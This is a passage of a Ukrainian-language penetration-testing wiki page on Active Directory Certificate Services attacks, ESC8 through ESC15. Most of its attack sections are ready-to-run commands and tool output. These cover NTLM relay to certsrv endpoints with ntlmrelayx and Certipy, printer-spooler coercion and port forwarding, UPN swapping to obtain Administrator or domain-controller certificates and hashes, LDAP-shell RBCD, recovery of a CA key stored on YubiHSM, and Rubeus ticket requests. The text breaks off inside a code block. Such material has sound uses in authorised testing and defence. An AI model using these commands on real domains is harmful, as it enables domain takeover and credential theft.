#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Використання примітива за допомогою Certify 2.0

1. **Подайте запит на сертифікат, який залишиться *в очікуванні*.**  Для цього можна скористатися шаблоном, що вимагає схвалення керівником:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Додайте спеціальне розширення до запиту, що очікує на обробку** за допомогою нової команди `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Якщо в шаблоні ще не визначено розширення *Certificate Issuance Policies*, наведене вище значення збережеться після видачі.*

3. **Видайте сертифікат за запитом** (якщо ваша роль також має права *Manage Certificates* на затвердження) або зачекайте, доки оператор його затвердить.  Після видачі завантажте сертифікат:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Отриманий сертифікат тепер містить зловмисний OID політики видачі й може використовуватися в подальших атаках (наприклад, ESC13, для підвищення привілеїв у домені тощо).

> ПРИМІТКА:  Таку саму атаку можна виконати за допомогою Certipy ≥ 4.7 через команду `ca` і параметр `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Ретрансляція NTLM до HTTP-ендпоінтів AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Пояснення

> [!TIP]
> У середовищах, де **встановлено AD CS**, якщо існує **вразливий вебендпоінт реєстрації** та опубліковано принаймні один **шаблон сертифіката**, який дозволяє **реєстрацію комп’ютерів домену й автентифікацію клієнтів** (наприклад, стандартний шаблон **`Machine`**), зловмисник може **скомпрометувати будь-який комп’ютер, на якому активна служба спулера**!

AD CS підтримує кілька **методів реєстрації на основі HTTP**, доступних через додаткові серверні ролі, які можуть установити адміністратори. Ці інтерфейси для реєстрації сертифікатів через HTTP вразливі до **атак із ретрансляцією NTLM**. З **скомпрометованої машини зловмисник може видавати себе за будь-який обліковий запис AD, який проходить автентифікацію за допомогою вхідного NTLM-з’єднання**. Видаючи себе за обліковий запис жертви, зловмисник може звернутися до цих вебінтерфейсів, щоб **запросити сертифікат для автентифікації клієнта за допомогою шаблонів сертифікатів `User` або `Machine`**.

- **Вебінтерфейс реєстрації** (старіша ASP-програма, доступна за адресою `http://<caserver>/certsrv/`) за замовчуванням використовує лише HTTP, який не забезпечує захисту від атак із ретрансляцією NTLM. Крім того, через HTTP-заголовок Authorization він явно дозволяє лише автентифікацію NTLM, унеможливлюючи застосування безпечніших методів автентифікації, як-от Kerberos.
- **Служба реєстрації сертифікатів** (CES), вебслужба **політик реєстрації сертифікатів** (CEP) і **служба реєстрації мережевих пристроїв** (NDES) за замовчуванням підтримують автентифікацію Negotiate через HTTP-заголовок Authorization. Автентифікація Negotiate **підтримує і** Kerberos, і **NTLM**, що дозволяє зловмиснику **знизити рівень автентифікації до NTLM** під час атак із ретрансляцією. Хоча ці вебслужби за замовчуванням використовують HTTPS, сам по собі HTTPS **не захищає від атак із ретрансляцією NTLM**. Захист HTTPS-служб від атак із ретрансляцією NTLM можливий лише тоді, коли HTTPS поєднується з прив’язкою до каналу. На жаль, AD CS не активує розширений захист автентифікації в IIS, необхідний для прив’язки до каналу.<sup>[[6]](#references)</sup>

Поширена **проблема** атак із ретрансляцією NTLM — **коротка тривалість сеансів NTLM** і неможливість для зловмисника взаємодіяти зі службами, які **вимагають підписування NTLM**.

Однак це обмеження можна подолати, використавши атаку з ретрансляцією NTLM для отримання сертифіката користувача: термін дії сертифіката визначає тривалість сеансу, а сертифікат можна використовувати зі службами, які **вимагають підписування NTLM**. Інструкції щодо використання викраденого сертифіката наведено тут:


{{#ref}}
account-persistence.md
{{#endref}}

Ще одне обмеження атак із ретрансляцією NTLM полягає в тому, що **обліковий запис жертви має пройти автентифікацію на машині під контролем зловмисника**. Зловмисник може або чекати, або спробувати **примусово ініціювати** цю автентифікацію:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Експлуатація**

[**Certify**](https://github.com/GhostPack/Certify): його `cas` перелічує **активні HTTP-ендпоінти AD CS**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Властивість `msPKI-Enrollment-Servers` використовується корпоративними центрами сертифікації (CA) для зберігання кінцевих точок служби реєстрації сертифікатів (CES). Ці кінцеві точки можна розібрати й отримати їхній список за допомогою інструмента **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Зловживання за допомогою Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Зловживання за допомогою [Certipy](https://github.com/ly4k/Certipy)

За замовчуванням Certipy запитує сертифікат на основі шаблону `Machine` або `User`. Вибір шаблону залежить від того, чи закінчується ім’я облікового запису, автентифікацію якого ретранслюють, на `$`. Альтернативний шаблон можна вказати за допомогою параметра `-template`.

Потім для примусового ініціювання автентифікації можна застосувати техніку на кшталт [PetitPotam](https://github.com/ly4k/PetitPotam). Під час роботи з контролерами домену необхідно вказати `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Без розширення безпеки - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Пояснення

Цей **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) значення для **`msPKI-Enrollment-Flag`**, відомий як ESC9, не містить `szOID_NTDS_CA_SECURITY_EXT` Розширення SID із сертифіката. Старіші приклади ESC9 залежать від поведінки KDC у режимі сумісності (`StrongCertificateBindingEnforcement=1`) або окремий спосіб використання слабкого зіставлення Schannel. Значення `1` є **історичним параметром сумісності**, а не поточним налаштуванням за замовчуванням: за даними Microsoft, підтримку перевизначення KDC припинено з оновленням безпеки Windows від 9 вересня 2025 року. Перш ніж застосовувати застарілу методику, перевірте, яке саме оновлення встановлено на цільовій системі та який кінцевий пункт автентифікації вона використовує.<sup>[[7]](#references)</sup> Див. [рекомендації Microsoft щодо впровадження](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Умови, за яких значення цього прапорця набуває значення, включають:

- На старішому сумісному KDC чинна політика прив’язування сертифікатів дозволяє таке зіставлення; або ж кінцева точка Schannel окремо вмикає зіставлення UPN через `CertificateMappingMethods` біт `0x4`.
- Сертифікат позначено як `CT_FLAG_NO_SECURITY_EXTENSION` прапорець у `msPKI-Enrollment-Flag` налаштування.
- Сертифікат визначає будь-яке EKU для автентифікації клієнта.
- `GenericWrite` дозволи щодо будь-якого облікового запису дають змогу скомпрометувати інший.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Сценарій зловживання

Припустімо `John@corp.local` утримує `GenericWrite` права доступу до `Jane@corp.local`, з метою скомпрометувати `Administrator@corp.local`. Цей `ESC9` шаблон сертифіката, який `Jane@corp.local` має дозвіл на реєстрацію в, налаштований із `CT_FLAG_NO_SECURITY_EXTENSION` прапорець у його `msPKI-Enrollment-Flag` налаштування.

Спочатку, `Jane`хеш отримано за допомогою Shadow Credentials завдяки `John`належності `GenericWrite`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Після цього `Jane`: його `userPrincipalName` змінюють на `Administrator`, навмисно опускаючи доменну частину `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Ця зміна не порушує обмежень, оскільки `Administrator@corp.local` залишається окремим у складі `Administrator` як `userPrincipalName`.

Після цього шаблон сертифіката `ESC9`, позначений як вразливий, запитують як `Jane`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Зазначено, що `userPrincipalName` сертифіката відображає `Administrator` і не містить жодного «SID об’єкта».

Потім для `Jane` її `userPrincipalName` повертають до початкового значення — `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Спроба автентифікації за допомогою виданого сертифіката тепер дає NT-хеш облікового запису `Administrator@corp.local`. У команді необхідно вказати `-domain <domain>`, оскільки в сертифікаті не зазначено домен:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Слабкі зіставлення сертифікатів - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Пояснення

У контексті ESC10 часто розглядають дві окремі політики зіставлення сертифікатів. Перевіряйте налаштування на кінцевій точці, яка фактично обробляє відповідну автентифікацію:

- Schannel `CertificateMappingMethods` під `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` керує зіставленням клієнтських сертифікатів TLS на сервері застосунку. Біт UPN є `0x4`; типове значення — `0x18` (`0x8 | 0x10`) на оновлених системах.
- KDC `StrongCertificateBindingEnforcement` під `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` історично керував сумісністю прив’язки сертифікатів Kerberos. Значення `1` не є надійним поточним значенням за замовчуванням, а Microsoft припинила підтримку цього перевизначення в оновленні безпеки Windows від 9 вересня 2025 року. Сам по собі його стан не визначає, як Schannel зіставляє UPN.<sup>[[7]](#references)</sup>

**Випадок 1**

Історично, коли старіший KDC приймав `StrongCertificateBindingEnforcement=0`; перевірте рівень оновлень, оскільки в актуальних системах із встановленими виправленнями це перевизначення більше не підтримується.

**Випадок 2**

Коли кінцева точка Schannel для клієнтських сертифікатів має `CertificateMappingMethods` Біт UPN (`0x4`) увімкнено. Це окремий параметр, не пов’язаний із примусовим застосуванням суворої прив’язки KDC; для цього також потрібні сертифікат автентифікації клієнта, який можна отримати, і фактичний контроль над атрибутом зіставленого облікового запису.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Сценарій зловживання 1

У старішому розгортанні, де KDC досі визнає `StrongCertificateBindingEnforcement=0`, контроль над обліковим записом `userPrincipalName` може бути частиною шляху зі слабким зіставленням із іншим обліковим записом. Необхідні умови — випуск сертифіката, зіставлення, цільову ідентичність і успішну автентифікацію — потрібно перевіряти окремо; а `GenericWrite` Самого лише ACE або значення реєстру недостатньо, щоб встановити факт захоплення контролю.

Наприклад, наявність `GenericWrite` права доступу до `Jane@corp.local`, зловмисник прагне скомпрометувати `Administrator@corp.local`. Процедура аналогічна ESC9 і дає змогу використовувати будь-який шаблон сертифіката.

Спочатку, `Jane`хеш отримують за допомогою Shadow Credentials, експлуатуючи `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Згодом у `Jane` змінюють `userPrincipalName` на `Administrator`, навмисно пропускаючи частину `@corp.local`, щоб уникнути порушення обмеження.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Після цього запитується сертифікат, що дає змогу виконувати автентифікацію клієнта від імені `Jane`, із використанням шаблону `User` за замовчуванням.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Після цього для `Jane` параметр `userPrincipalName` повертається до свого початкового значення — `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Автентифікація за допомогою отриманого сертифіката дасть змогу отримати NT-хеш `Administrator@corp.local`. Оскільки сертифікат не містить відомостей про домен, його потрібно вказати в команді.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Сценарій зловживання 2

Якщо `CertificateMappingMethods` містить бітовий прапорець `UPN` (`0x4`), обліковий запис A із дозволами `GenericWrite` може скомпрометувати будь-який обліковий запис B, у якого немає властивості `userPrincipalName`, зокрема облікові записи комп’ютерів і вбудований обліковий запис адміністратора домену `Administrator`.

Тут мета — скомпрометувати `DC$@corp.local`: спочатку отримати хеш `Jane` за допомогою Shadow Credentials, скориставшись `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Після цього для `Jane` значення `userPrincipalName` встановлюється на `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Сертифікат для автентифікації клієнта запитується як `Jane` з використанням стандартного шаблону `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

У `Jane` `userPrincipalName` після цього процесу повертається до початкового стану.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Для автентифікації через Schannel використовується параметр `-ldap-shell` інструмента Certipy, що вказує на успішну автентифікацію як `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Через оболонку LDAP команди на кшталт `set_rbcd` дають змогу здійснювати атаки з використанням обмеженого делегування на основі ресурсів (RBCD), що потенційно може призвести до компрометації контролера домену.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Ця вразливість також поширюється на будь-який обліковий запис користувача, у якого немає `userPrincipalName` або він не відповідає `sAMAccountName`. Обліковий запис `Administrator@corp.local` за замовчуванням є особливо привабливою ціллю через його підвищені привілеї LDAP і відсутність `userPrincipalName` за замовчуванням.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Ретрансляція NTLM до ICPR — ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Пояснення

Якщо сервер CA не налаштовано з `IF_ENFORCEENCRYPTICERTREQUEST`, це дає змогу здійснювати атаки ретрансляції NTLM без підписування через службу RPC. [Джерело тут](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

За допомогою `certipy` можна перевірити, чи параметр `Enforce Encryption for Requests` вимкнено; у такому разі certipy покаже вразливості `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Сценарій зловживання

Потрібно налаштувати сервер для ретрансляції:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Примітка: Для контролерів домену потрібно вказати `-template` у DomainController.

Або за допомогою [форку impacket від sploutchy](https://github.com/sploutchy/impacket) :

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Доступ до оболонки центру сертифікації ADCS із YubiHSM — ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Пояснення

Адміністратори можуть налаштувати центр сертифікації так, щоб він зберігав ключ на зовнішньому пристрої, наприклад «Yubico YubiHSM2».

Якщо USB-пристрій підключено до сервера центру сертифікації через USB-порт або, якщо сервер центру сертифікації є віртуальною машиною, через сервер USB-пристроїв, постачальнику сховища ключів потрібен ключ автентифікації (який іноді називають «паролем»), щоб створювати та використовувати ключі в YubiHSM.

Цей ключ/пароль зберігається у відкритому вигляді в реєстрі за шляхом `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Посилання [тут](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Сценарій зловживання

Якщо приватний ключ центру сертифікації зберігається на фізичному USB-пристрої, то, отримавши доступ до оболонки, його можна відновити.

Спочатку потрібно отримати сертифікат центру сертифікації (він є публічним), а потім:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Нарешті, скористайтеся командою certutil `-sign`, щоб створити новий довільний сертифікат за допомогою сертифіката ЦС та його приватного ключа.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Зловживання прив’язкою групи до OID — ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Пояснення

Атрибут `msPKI-Certificate-Policy` дає змогу додати політику видачі до шаблону сертифіката. Об’єкти `msPKI-Enterprise-Oid`, що відповідають за політики видачі, можна знайти в контексті іменування конфігурації (CN=OID,CN=Public Key Services,CN=Services) контейнера OID інфраструктури відкритих ключів (PKI). Політику можна пов’язати з групою AD за допомогою атрибута `msDS-OIDToGroupLink` цього об’єкта. Завдяки цьому система може авторизувати користувача, який пред’являє сертифікат, так, ніби він є членом цієї групи. [Посилання тут](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Іншими словами, якщо користувач має дозвіл на отримання сертифіката, а сертифікат пов’язаний із групою через OID, користувач може успадкувати привілеї цієї групи.

Скористайтеся [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1), щоб знайти OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Сценарій зловживання

Знайдіть дозвіл користувача, який можна використати через `certipy find` або `Certify.exe find /showAllPermissions`.

Якщо `John` має дозвіл на реєстрацію `VulnerableTemplate`, користувач може успадкувати привілеї групи `VulnerableGroup`.

Для цього достатньо вказати шаблон — і користувач отримає сертифікат із правами OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Зловживання явним зіставленням сертифікатів — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Пояснення

Опис за адресою https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping надзвичайно докладний. Нижче наведено цитату з оригінального тексту.<sup>[[14]](#references)</sup>

ESC14 стосується вразливостей, що виникають через «слабке явне зіставлення сертифікатів», насамперед унаслідок неправильного використання або небезпечного налаштування атрибута `altSecurityIdentities` в облікових записах користувачів чи комп’ютерів Active Directory. Цей багатозначний атрибут дає адміністраторам змогу вручну пов’язувати сертифікати X.509 з обліковим записом AD для автентифікації. Якщо такі явні зіставлення задано, вони можуть мати пріоритет над стандартною логікою зіставлення сертифікатів, яка зазвичай спирається на UPN або DNS-імена в SAN сертифіката чи на SID, вбудований у розширення безпеки `szOID_NTDS_CA_SECURITY_EXT`.

«Слабке» зіставлення виникає, коли рядкове значення, використане в атрибуті `altSecurityIdentities` для ідентифікації сертифіката, є надто загальним, легко вгадується, спирається на неунікальні поля сертифіката або використовує компоненти сертифіката, які легко підробити. Якщо зловмисник може отримати або створити сертифікат, атрибути якого відповідають такому слабко визначеному явному зіставленню для привілейованого облікового запису, він може використати цей сертифікат, щоб автентифікуватися від імені цього облікового запису та видати себе за нього.

Приклади потенційно слабких рядків зіставлення `altSecurityIdentities`:

- Зіставлення лише за поширеним загальним іменем суб’єкта (Common Name, CN): наприклад, `X509:<S>CN=SomeUser`. Зловмисник може мати змогу отримати сертифікат із таким CN із менш захищеного джерела.
- Використання надто загальних розрізнюваних імен видавця (Issuer DN) або суб’єкта (Subject DN) без додаткового уточнення, як-от конкретного серійного номера чи ідентифікатора ключа суб’єкта: наприклад, `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Використання інших передбачуваних шаблонів або некриптографічних ідентифікаторів, яким зловмисник може забезпечити відповідність у сертифікаті, що він може законно отримати або підробити (якщо він скомпрометував CA або знайшов вразливий шаблон, як у ESC1).

Атрибут `altSecurityIdentities` підтримує різні формати зіставлення, зокрема:

- `X509:<I>IssuerDN<S>SubjectDN` (зіставлення за повними DN видавця та суб’єкта)
- `X509:<SKI>SubjectKeyIdentifier` (зіставлення за значенням розширення сертифіката «Ідентифікатор ключа суб’єкта»)
- `X509:<SR>SerialNumberBackedByIssuerDN` (зіставлення за серійним номером із неявним уточненням за DN видавця) — це не стандартний формат; зазвичай використовується `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (зіставлення за іменем RFC822, зазвичай адресою електронної пошти, із SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (зіставлення за SHA1-хешем необробленого відкритого ключа сертифіката — зазвичай надійне)

Безпека цих зіставлень залежить від ідентифікаторів у зіставленні. Microsoft класифікує зіставлення на основі адрес електронної пошти або імен суб’єктів, зокрема `X509:<RFC822>`, як **слабкі**. У режимі Full Enforcement сертифікат без надійного зіставлення відхиляється; оновлення безпеки Windows за вересень 2025 року усунуло можливість повернутися до режиму Compatibility. Тому саме по собі слабке зіставлення нині не є надійним шляхом для видавання себе за інший обліковий запис. Перш ніж оцінювати сценарій зі слабким зіставленням, перевірте фактичний рівень оновлень контролера домену та його поведінку щодо зіставлення сертифікатів. Доступ на запис до `altSecurityIdentities` — окрема зачіпка: зловмисник, який має відповідний довірений сертифікат, може мати змогу додати **надійне** явне зіставлення, якщо це дозволяють фактичні права доступу й перевірка сертифіката. Див. [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) та [дослідження ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Помилки автентифікації за сертифікатом також потребують діагностики: вимкнений цільовий обліковий запис або пароль, термін дії якого минув, можуть перешкодити входу, навіть якщо сам сертифікат залишається чинним.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Сценарій зловживання

ESC14 націлений на **явні зіставлення сертифікатів** в Active Directory (AD), зокрема на атрибут `altSecurityIdentities`. Якщо цей атрибут задано (навмисно або через помилку конфігурації), зловмисники можуть видавати себе за власників облікових записів, надаючи сертифікати, що відповідають зіставленню.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Сценарій A: зловмисник може записувати дані до `altSecurityIdentities`

 **Передумова**: зловмисник має право запису до атрибута `altSecurityIdentities` цільового облікового запису або право надати собі такий доступ завдяки одному з наведених нижче прав щодо цільового об’єкта AD:  
- Право запису властивості `altSecurityIdentities`  
- Право запису властивості `Public-Information`  
- Право запису властивості (усіх)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Власник*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Сценарій B: ціль має слабке зіставлення через X509RFC822 (електронна пошта)

- **Історична/умовна передумова**: ціль має слабке зіставлення X509RFC822 в `altSecurityIdentities`, зловмисник може редагувати атрибут `mail` користувача, для якого оформлюється сертифікат, а відповідний шаблон включає цю адресу електронної пошти до сертифіката для автентифікації клієнта без конфліктної прив’язки SID. Для автентифікації також потрібне середовище, яке досі приймає слабке зіставлення; режим Full Enforcement відхиляє зіставлення сертифікатів, що є лише слабкими. Самої можливості запису до атрибута `mail` недостатньо — це лише зачіпка.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Сценарій C: ціль має зіставлення X509IssuerSubject

- **Передумова**: ціль має слабке явне зіставлення X509IssuerSubject в `altSecurityIdentities`. Зловмисник може задати атрибут `cn` або `dNSHostName` для облікового запису жертви так, щоб він відповідав суб’єкту зіставлення X509IssuerSubject цілі. Потім зловмисник може оформити сертифікат від імені жертви й використати його для автентифікації від імені цілі.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Сценарій D: ціль має зіставлення X509SubjectOnly

- **Передумова**: ціль має слабке явне зіставлення X509SubjectOnly в `altSecurityIdentities`. Зловмисник може задати атрибут `cn` або `dNSHostName` для облікового запису жертви так, щоб він відповідав суб’єкту зіставлення X509SubjectOnly цілі. Потім зловмисник може оформити сертифікат від імені жертви й використати його для автентифікації від імені цілі.
### <span class="translation-source-anchor" id="concrete-operations"></span>Конкретні дії
#### <span class="translation-source-anchor" id="scenario-a"></span>Сценарій A

Запитайте сертифікат за шаблоном сертифіката `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Збережіть і конвертуйте сертифікат

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Автентифікуватися (за допомогою сертифіката)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Очищення (необов’язково)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Докладніші методи атак для різних сценаріїв наведено тут: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Політики застосунків EKUwu(CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Пояснення

[Оригінальне дослідження ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) пояснює, як політики застосунків, зазначені в запиті для шаблону V1, можуть замінити налаштований Extended Key Usage на **центрі сертифікації, що видає сертифікати, без установленого патча**.<sup>[[15]](#references)</sup> Для цього також потрібен опублікований шаблон, доступний для реєстрації, який дозволяє необхідні властивості суб’єкта й запиту та не вимагає затвердження або підпису, що перешкоджали б видачі. Самих лише прав на реєстрацію недостатньо, щоб довести можливість експлуатації. Використання Certificate Request Agent може додатково залежати від відповідного другого шаблону й обмежень для агентів реєстрації; перш ніж стверджувати, що цей шлях можливий, перевірте стан патчів центру сертифікації та результат видачі сертифіката.

### <span class="translation-source-anchor" id="abuse-7"></span>Експлуатація

[Документація Certipy щодо підвищення привілеїв](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) містить докладніші приклади використання.<sup>[[14]](#references)</sup>


Команда `find` у Certipy може допомогти виявити шаблони V1, потенційно вразливі до ESC15, якщо центр сертифікації не має встановленого патча.

```bash
